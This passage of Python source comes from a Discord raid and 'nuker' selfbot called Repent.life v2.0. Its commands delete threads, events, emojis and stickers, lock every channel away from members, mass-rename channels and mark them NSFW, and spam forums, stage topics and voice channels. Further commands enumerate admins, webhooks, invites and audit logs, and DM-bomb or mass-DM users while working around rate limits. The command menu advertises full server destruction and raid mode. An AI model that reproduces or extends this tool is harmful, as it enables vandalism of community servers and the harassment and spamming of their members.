async def threaddel(ctx):
    """Delete all active threads in the server."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    threads = list(guild.threads)
    s, f = await mass_action(threads, lambda t: t.delete(), delay=0.3, max_concurrent=5)
    # Also archived threads
    for channel in guild.text_channels:
        try:
            archived = [t async for t in channel.archived_threads(limit=100)]
            await mass_action(archived, lambda t: t.delete(), delay=0.3, max_concurrent=5)
        except Exception:
            pass
    await ctx.send(f"Deleted {s}/{s+f} threads.", delete_after=5)

@bot.command()
async def forumspam(ctx, *, topic: str = "nuked"):
    """Spam forum posts if the channel is a forum."""
    channel = ctx.channel
    if not isinstance(channel, discord.ForumChannel):
        return await ctx.send("This is not a forum channel.", delete_after=5)
    posts = []
    for i in range(15):
        try:
            title = f"{topic}-{generate_insult()}-{random.randint(100,9999)}"
            post, _ = await channel.create_thread(name=title[:100], content="@everyone @here")
            posts.append(post)
            await asyncio.sleep(0.3)
        except Exception:
            pass
    await ctx.send(f"Created {len(posts)} forum posts.", delete_after=5)

@bot.command()
async def stagespam(ctx, *, topic: str = "REPENT.LIFE"):
    """Create stage instances with absurd topics."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    for channel in guild.stage_channels:
        for _ in range(5):
            try:
                await channel.create_instance(topic=f"{topic} {random.randint(1,99999)}")
            except Exception:
                pass
    await ctx.send("Stage spam done.", delete_after=3)

@bot.command()
async def eventdel(ctx):
    """Delete all scheduled events."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    try:
        events = await guild.fetch_scheduled_events()
        s, f = await mass_action(events, lambda e: e.delete(), delay=0.2, max_concurrent=5)
        await ctx.send(f"Deleted {s}/{s+f} events.", delete_after=5)
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

@bot.command()
async def emojidel(ctx):
    """Delete all custom emojis."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    emojis = list(guild.emojis)
    s, f = await mass_action(emojis, lambda e: e.delete(reason="emojidel"), delay=0.3, max_concurrent=5)
    await ctx.send(f"Deleted {s}/{s+f} emojis.", delete_after=5)

@bot.command()
async def stickerdel(ctx):
    """Delete all custom stickers."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    try:
        stickers = await guild.fetch_stickers()
        s, f = await mass_action(stickers, lambda s: s.delete(reason="stickerdel"), delay=0.3, max_concurrent=5)
        await ctx.send(f"Deleted {s}/{s+f} stickers.", delete_after=5)
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

@bot.command()
async def vcspam(ctx, amount: int = 20):
    """Create mass voice channels."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    success = 0
    for _ in range(amount):
        try:
            await guild.create_voice_channel(
                f"{generate_insult()}-{random.randint(1,999)}",
                reason="vcspam"
            )
            success += 1
            await asyncio.sleep(0.2)
        except Exception:
            pass
    await ctx.send(f"Created {success} voice channels.", delete_after=5)

@bot.command()
async def slowspam(ctx, seconds: int = 21600):
    """Set slowmode to max on ALL text channels."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in guild.text_channels if c.permissions_for(ctx.me).manage_channels]
    s, f = await mass_action(
        channels,
        lambda c: c.edit(slowmode_delay=min(seconds, 21600), reason="slowspam"),
        delay=0.3, max_concurrent=5
    )
    await ctx.send(f"Set slowmode on {s}/{s+f} channels.", delete_after=5)

@bot.command()
async def lockdown(ctx):
    """Deny @everyone VIEW_CHANNEL on all channels (server lockdown)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    everyone = guild.default_role
    channels = [c for c in guild.channels if c.permissions_for(ctx.me).manage_permissions]
    s, f = await mass_action(
        channels,
        lambda c: c.set_permissions(everyone, view_channel=False, reason="lockdown"),
        delay=0.3, max_concurrent=5
    )
    await ctx.send(f"Lockdown applied to {s}/{s+f} channels. Server is blind.", delete_after=5)

@bot.command()
async def renameall(ctx, *, name: str = "nuked-by-repent"):
    """Rename ALL channels to the same name."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in guild.channels if c.permissions_for(ctx.me).manage_channels]
    s, f = await mass_action(
        channels,
        lambda c: c.edit(name=f"{name}-{random.randint(1,99)}", reason="renameall"),
        delay=0.2, max_concurrent=5
    )
    await ctx.send(f"Renamed {s}/{s+f} channels.", delete_after=5)

@bot.command()
async def topicspam(ctx, *, topic: str = "@everyone GET NUKED BY REPENT.LIFE"):
    """Set all text channel topics/descriptions."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in guild.text_channels if c.permissions_for(ctx.me).manage_channels]
    s, f = await mass_action(
        channels,
        lambda c: c.edit(topic=topic, reason="topicspam"),
        delay=0.3, max_concurrent=5
    )
    await ctx.send(f"Spammed topic on {s}/{s+f} channels.", delete_after=5)

@bot.command()
async def nsfwspam(ctx):
    """Toggle NSFW on all text channels."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in guild.text_channels if c.permissions_for(ctx.me).manage_channels]
    s, f = await mass_action(
        channels,
        lambda c: c.edit(nsfw=True, reason="nsfwspam"),
        delay=0.3, max_concurrent=5
    )
    await ctx.send(f"NSFW'd {s}/{s+f} channels.", delete_after=5)

@bot.command()
async def agespam(ctx):
    """Set age_restricted on all voice channels."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    channels = [c for c in guild.voice_channels if c.permissions_for(ctx.me).manage_channels]
    s, f = await mass_action(
        channels,
        lambda c: c.edit(user_limit=1, reason="agespam"),
        delay=0.3, max_concurrent=5
    )
    await ctx.send(f"Capped {s}/{s+f} voice channels to 1 user.", delete_after=5)


# ═══════════════════════════════════════════════════════════════════════════════
#  RECON / INTELLIGENCE  (new)
# ═══════════════════════════════════════════════════════════════════════════════

@bot.command()
async def adminscan(ctx):
    """List all members with dangerous permissions."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    lines = []
    for member in guild.members:
        perms = member.guild_permissions
        dangerous = []
        if perms.administrator:
            dangerous.append("ADMIN")
        if perms.ban_members:
            dangerous.append("BAN")
        if perms.kick_members:
            dangerous.append("KICK")
        if perms.manage_guild:
            dangerous.append("MANAGE_GUILD")
        if perms.manage_roles:
            dangerous.append("MANAGE_ROLES")
        if perms.manage_channels:
            dangerous.append("MANAGE_CHANNELS")
        if perms.manage_webhooks:
            dangerous.append("WEBHOOKS")
        if perms.mention_everyone:
            dangerous.append("@EVERYONE")
        if dangerous:
            lines.append(f"{member} ({member.id}): {', '.join(dangerous)}")
    if not lines:
        return await ctx.send("No dangerous perms found.", delete_after=5)
    for chunk in chunk_list(lines, 15):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command()
async def botscan(ctx):
    """List all bot accounts in the server."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    bots = [m for m in guild.members if m.bot]
    if not bots:
        return await ctx.send("No bots found.", delete_after=5)
    lines = [f"{b} ({b.id}) — {b.top_role.name if b.top_role else 'no role'}" for b in bots]
    for chunk in chunk_list(lines, 20):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command()
async def whscan(ctx):
    """Enumerate all webhooks in the server."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    all_hooks = []
    for channel in guild.text_channels:
        if channel.permissions_for(ctx.me).manage_webhooks:
            try:
                hooks = await channel.webhooks()
                all_hooks.extend(hooks)
            except Exception:
                pass
    if not all_hooks:
        return await ctx.send("No webhooks found.", delete_after=5)
    lines = [f"{h.name} in #{h.channel} — {h.url[:60]}..." for h in all_hooks[:30]]
    for chunk in chunk_list(lines, 15):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command()
async def invitescan(ctx):
    """List all invites in the server."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    try:
        invites = await guild.invites()
        if not invites:
            return await ctx.send("No invites found.", delete_after=5)
        lines = [f"{i.code} — {i.uses} uses — by {i.inviter} — exp: {i.max_age}" for i in invites[:30]]
        for chunk in chunk_list(lines, 15):
            await ctx.send("```\n" + "\n".join(chunk) + "\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

@bot.command()
async def auditscrape(ctx, limit: int = 50):
    """Scrape recent audit log entries."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    if not guild.me.guild_permissions.view_audit_log:
        return await ctx.send("Need VIEW_AUDIT_LOG.", delete_after=5)
    lines = []
    try:
        async for entry in guild.audit_logs(limit=min(limit, 100)):
            lines.append(f"{entry.action.name} | {entry.user} | target={entry.target} | reason={entry.reason}")
        for chunk in chunk_list(lines, 15):
            await ctx.send("```\n" + "\n".join(chunk) + "\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

@bot.command()
async def rolemap(ctx):
    """Map all roles and their member counts."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    lines = []
    for role in sorted(guild.roles, reverse=True):
        count = len(role.members)
        lines.append(f"{role.name} (pos={role.position}, color={str(role.colour)}, members={count})")
    for chunk in chunk_list(lines, 15):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

@bot.command()
async def channellist(ctx):
    """List all channels with IDs and types."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    lines = []
    for ch in guild.channels:
        lines.append(f"{ch.name} | {ch.type.name} | id={ch.id}")
    for chunk in chunk_list(lines, 20):
        await ctx.send("```\n" + "\n".join(chunk) + "\n```")

# ═══════════════════════════════════════════════════════════════════════════════
#  DM VECTORS  (enhanced)
# ═══════════════════════════════════════════════════════════════════════════════

@bot.command()
async def dmall(ctx, *, message: str):
    """DM ALL members in the current server (not just friends)."""
    guild = ctx.guild
    if not guild:
        return await ctx.send("Server only.", delete_after=5)
    members = [m for m in guild.members if not m.bot and m.id != bot.user.id]
    if not members:
        return await ctx.send("No members to DM.", delete_after=5)
    status = await ctx.send(f"DMing {len(members)} members from this server...")
    count = 0
    for member in members:
        try:
            await member.send(message)
            count += 1
            await asyncio.sleep(random_delay(1.0, 2.5))
        except discord.HTTPException as e:
            if e.status == 429:
                await asyncio.sleep(float(getattr(e, 'retry_after', 5)) + 1)
            continue
        except Exception:
            continue
    await status.edit(content=f"DM'd {count}/{len(members)} members.")

@bot.command()
async def dmbomb(ctx, user: discord.User, count: int = 10, *, message: str = "bombed"):
    """Rapid-fire DM a single user."""
    count = min(count, 50)
    sem = asyncio.Semaphore(3)
    async def _send():
        async with sem:
            try:
                await user.send(message)
                await asyncio.sleep(random_delay(0.3, 0.8))
            except discord.HTTPException as e:
                if e.status == 429:
                    await asyncio.sleep(float(getattr(e, 'retry_after', 2)) + 0.5)
            except Exception:
                pass
    await asyncio.gather(*[_send() for _ in range(count)], return_exceptions=True)
    await ctx.send(f"Sent {count} DMs to {user.mention}.", delete_after=3)

# ═══════════════════════════════════════════════════════════════════════════════
#  EDIT
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def edit(ctx, msg_id: int, *, content: str):
    try:
        msg = await ctx.channel.fetch_message(msg_id)
        if msg.author.id == bot.user.id:
            await msg.edit(content=content)
            await ctx.send("Edited.", delete_after=3)
        else:
            await ctx.send("Can only edit own messages.", delete_after=5)
    except Exception as e:
        await ctx.send(f"Error: {e}", delete_after=5)

# ═══════════════════════════════════════════════════════════════════════════════
#  UTILITIES
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def autoping(ctx, user: discord.User, interval: int):
    task_id = f"ping_{ctx.channel.id}"
    prev = active_tasks.pop(task_id, None)
    if prev and not prev.done():
        prev.cancel()
    async def ping_loop():
        try:
            while True:
                await ctx.send(user.mention)
                await asyncio.sleep(interval)
        except asyncio.CancelledError:
            pass
        except Exception:
            pass
    active_tasks[task_id] = asyncio.create_task(ping_loop())
    await ctx.send(f"Pinging {user.mention} every {interval}s", delete_after=3)

@bot.command()
async def stopautoping(ctx):
    task_id = f"ping_{ctx.channel.id}"
    task = active_tasks.pop(task_id, None)
    if task and not task.done():
        task.cancel()
        await ctx.send("Stopped", delete_after=3)
    else:
        await ctx.send("No active ping", delete_after=3)

@bot.command()
async def status(ctx, *, text: str):
    try:
        await bot.change_presence(activity=discord.CustomActivity(name=text))
        await ctx.send(f"Status: {text}", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def stream(ctx, *, text: str):
    try:
        await bot.change_presence(activity=discord.Streaming(name=text, url="https://repent.life"))
        await ctx.send(f"Streaming: {text}", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def play(ctx, *, text: str):
    try:
        await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.listening, name=text))
        await ctx.send(f"Listening: {text}", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def ping(ctx):
    await ctx.send(f"Latency: {round(bot.latency * 1000)}ms", delete_after=10)

@bot.command()
async def uptime(ctx):
    seconds = int(time.time() - start_time)
    h, r = divmod(seconds, 3600)
    m, s = divmod(r, 60)
    await ctx.send(f"Uptime: {h}h {m}m {s}s", delete_after=10)

@bot.command(aliases=['ui'])
async def userinfo(ctx, user: discord.User = None):
    user = user or ctx.author
    member = None
    try:
        member = await ctx.guild.fetch_member(user.id) if ctx.guild else None
    except Exception:
        pass
    created = user.created_at.strftime('%m/%d/%Y')
    created_ago = (discord.utils.utcnow() - user.created_at).days
    joined_str, joined_ago = "N/A", "N/A"
    roles, key_perms = [], []
    if member:
        if member.joined_at:
            joined_str = member.joined_at.strftime('%m/%d/%Y')
            joined_ago = (discord.utils.utcnow() - member.joined_at).days
        roles = [r.name for r in member.roles if r.name != "@everyone"]
        perms = member.guild_permissions
        key_perms = [p for p, v in {
            "Admin": perms.administrator, "Ban": perms.ban_members,
            "Kick": perms.kick_members, "ManageMsgs": perms.manage_messages,
            "ManageGuild": perms.manage_guild, "MentionEveryone": perms.mention_everyone,
            "ManageRoles": perms.manage_roles, "ManageChannels": perms.manage_channels,
            "Webhooks": perms.manage_webhooks, "ViewAudit": perms.view_audit_log
        }.items() if v]
    text = f"""```ini
[User Info]
Name      : {user.name}
ID        : {user.id}
Created   : {created} ({created_ago}d ago)
Joined    : {joined_str} ({joined_ago}d ago)
Roles     : {', '.join(roles) if roles else 'None'}
Perms     : {', '.join(key_perms) if key_perms else 'None'}
```"""
    await ctx.send(text)

@bot.command()
async def serverinfo(ctx):
    guild = ctx.guild
    if not guild:
        return await ctx.send("Not in a server.", delete_after=5)
    created = guild.created_at.strftime('%m/%d/%Y')
    ago = (discord.utils.utcnow() - guild.created_at).days
    await ctx.send(f"""```ini
[Server Info]
Name      : {guild.name}
ID        : {guild.id}
Owner     : {guild.owner}
Members   : {guild.member_count}
Channels  : {len(guild.channels)} ({len(guild.text_channels)} text, {len(guild.voice_channels)} voice)
Roles     : {len(guild.roles)}
Emojis    : {len(guild.emojis)}
Boosts    : {guild.premium_subscription_count} (Tier {guild.premium_tier})
Created   : {created} ({ago}d ago)
```""")

@bot.command()
async def cloak(ctx, *, new_name: str):
    if not ctx.guild:
        return await ctx.send("Server only.", delete_after=5)
    try:
        await ctx.guild.me.edit(nick=new_name)
        await ctx.send(f"Nick: {new_name}", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command(aliases=['av'])
async def avatar(ctx, user: discord.User = None):
    user = user or ctx.author
    await ctx.send(f"Avatar: {user.avatar.url if user.avatar else 'No avatar'}")

@bot.command()
async def setpfp(ctx, url: str):
    try:
        async with bot.session.get(url) as resp:
            if resp.status != 200:
                return await ctx.send("Failed to download.", delete_after=5)
            await bot.user.edit(avatar=await resp.read())
            await ctx.send("PFP updated.", delete_after=3)
    except Exception as e:
        await ctx.send(f"Failed: {e}", delete_after=5)

@bot.command()
async def pp(ctx, user: str):
    uid = uid_from_mention(user)
    if not uid:
        try:
            uid = int(user)
        except ValueError:
            return await ctx.send("Invalid user.", delete_after=5)
    member = ctx.guild.get_member(uid) if ctx.guild else None
    if not member:
        try:
            member = await ctx.guild.fetch_member(uid)
        except Exception:
            return await ctx.send("User not found.", delete_after=5)
    pct = random.randint(0, 100)
    bar = "=" * (pct // 10)
    await ctx.send(f"{member.mention}'s pp:\n8{bar}D ({pct}%)")

@bot.command()
async def translate(ctx):
    await ctx.send(f"Token:\n```{ctx.author.id}:{ctx.author.name}:0```")

@bot.command()
async def hack(ctx, *, user: str):
    uid = uid_from_mention(user)
    if not uid:
        try:
            uid = int(user)
        except ValueError:
            return await ctx.send("Invalid user ID or mention.", delete_after=5)
    target = bot.get_user(uid) or await bot.fetch_user(uid)
    if not target:
        return await ctx.send("User not found.", delete_after=5)
    await ctx.send(f"Token for {target}:\n```{target.id}:{target.name}:0```")

@bot.command()
async def ai(ctx, *, prompt: str):
    reply = await groq_chat([
        {"role": "system", "content": "You are a helpful assistant. Keep responses concise."},
        {"role": "user", "content": prompt}
    ])
    await ctx.reply(reply)

@bot.command()
async def silent(ctx):
    """Toggle silent mode (suppresses banner refresh on commands)."""
    global silent_mode
    silent_mode = not silent_mode
    await ctx.send(f"Silent mode: {'ON' if silent_mode else 'OFF'}", delete_after=3)

@bot.command()
async def raid(ctx):
    """Toggle global raid mode (auto-delete commands faster)."""
    global raid_mode
    raid_mode = not raid_mode
    await ctx.send(f"Raid mode: {'ON' if raid_mode else 'OFF'}", delete_after=3)

@bot.command()
async def shutdown(ctx):
    await ctx.send("Shutting down...", delete_after=2)
    await bot.close()


# ═══════════════════════════════════════════════════════════════════════════════
#  COMMAND LIST
# ═══════════════════════════════════════════════════════════════════════════════
@bot.command()
async def cmds(ctx):
    msg = await ctx.send("""```asciidoc
= Repent.life v2.0 - Command List =

[Reaction]
  react <user> <emoji> [...]   - Auto-react to user
  stop <user>                  - Stop reacting
  stop2 <user> <emoji>         - Remove one emoji
  clear                        - Clear all targets
  reactbomb [msg_id]           - React-spam a message

[Messaging]
  spam <msg> <count>           - Spam (max 200)
  sspam <msg> <count>          - Super spam (max 2000)
  say <msg>                    - Send and delete cmd
  embed <title> | <desc>       - Rich embed
  copy <msg_id>                - Copy a message
  type <msg>                   - Typewriter effect
  tts <msg>                    - TTS message
  emoji <emoji>                - Send emojis
  loop <count> <delay> <msg>   - Loop send
  endloop                      - Stop loop
  chatpack <user>              - Enable pack mode (SEQUENTIAL, fixed)
  end                          - End chatpack
  massdm <msg>                 - DM all friends
  dm <user> <msg>              - DM a user
  dmall <msg>                  - DM ALL server members
  dmbomb <user> <count> <msg>  - Rapid DM a user
  webhook <msg> <count>        - Webhook spam
  multicast <msg>              - Send to ALL channels
  everyone <msg>               - @everyone blast all channels
  typespam <seconds>           - Fake typing indicator
  editspam <new_text>          - Edit all your recent msgs
  pinspam [amount]             - Pin last N messages
  unpinall                     - Unpin everything
  snipe                        - Show last deleted message

[Auto Reply]
  addreply <trigger> <reply>   - Add auto-reply
  removereply <trigger>        - Remove auto-reply
  listreplies                  - List all triggers

[Logs]
  showlogs [channel_id]        - Show message logs
  clearlogs                    - Clear all logs

[Purge / Delete]
  p <amount>                   - Purge your messages
  bypass <amount>              - Slow purge (ratelimit bypass)
  pall <amount>                - Purge ALL users' messages
  delete <amount>              - Purge + announce spam

[Nuke Commands]
  vanish                       - Delete all, ban all, leave
  repentyoursins               - Full server destruction
  nuke                         - Channels + webhook spam

[Server Annihilation - NEW]
  massnick [nickname]          - Rename all members
  massrole [amount]            - Create spam roles
  roledel                      - Delete all roles
  rolegive [user]              - Give all roles to user
  rolestrip [user]             - Strip all roles from user
  categorynuke                 - Delete all categories
  threaddel                    - Delete all threads
  forumspam [topic]            - Spam forum posts
  stagespam [topic]            - Spam stage instances
  eventdel                     - Delete scheduled events
  emojidel                     - Delete all emojis
  stickerdel                   - Delete all stickers
  vcspam [amount]              - Create mass voice channels
  slowspam [seconds]           - Max slowmode all channels
  lockdown                     - Deny @everyone VIEW_CHANNEL
  renameall [name]             - Rename all channels
  topicspam [topic]            - Spam all channel topics
  nsfwspam                     - NSFW all text channels
  agespam                      - Cap voice channels to 1

[Recon / Intel - NEW]
  adminscan                    - Members with dangerous perms
  botscan                      - List all bots
  whscan                       - Enumerate webhooks
  invitescan                   - List all invites
  auditscrape [limit]          - Scrape audit log
  rolemap                      - Map roles + member counts
  channellist                  - List all channels

[Utilities]
  autoping <user> <interval>   - Auto ping loop
  stopautoping                 - Stop auto ping
  status <text>                - Custom status
  stream <text>                - Streaming status
  play <text>                  - Listening status
  ping                         - Bot latency
  uptime                       - Bot uptime
  userinfo [user]              - User info
  serverinfo                   - Server info
  avatar [user]                - Show avatar
  setpfp <url>                 - Change profile pic
  cloak <name>                 - Change nickname
  pp <user>                    - PP size checker
  hack <user>                  - Fake token reveal
  translate                    - Self token reveal
  ai <prompt>                  - Groq AI chat
  silent                       - Toggle silent mode
  raid                         - Toggle raid mode
  shutdown                     - Kill the bot
  cmds                         - This menu
```""")
    await asyncio.sleep(20)
    await safe_delete(msg)

# ═══════════════════════════════════════════════════════════════════════════════
#  CLEANUP
# ═══════════════════════════════════════════════════════════════════════════════
def on_exit():
    print("\n[Repent v2] Clean exit.")

atexit.register(on_exit)

# ═══════════════════════════════════════════════════════════════════════════════
#  RUN
# ═══════════════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    try:
        bot.run(TOKEN, reconnect=True)
    except discord.LoginFailure:
        print("[!] Invalid token. Check token.json")
    except Exception as e:
        print(f"[!] Fatal error: {e}")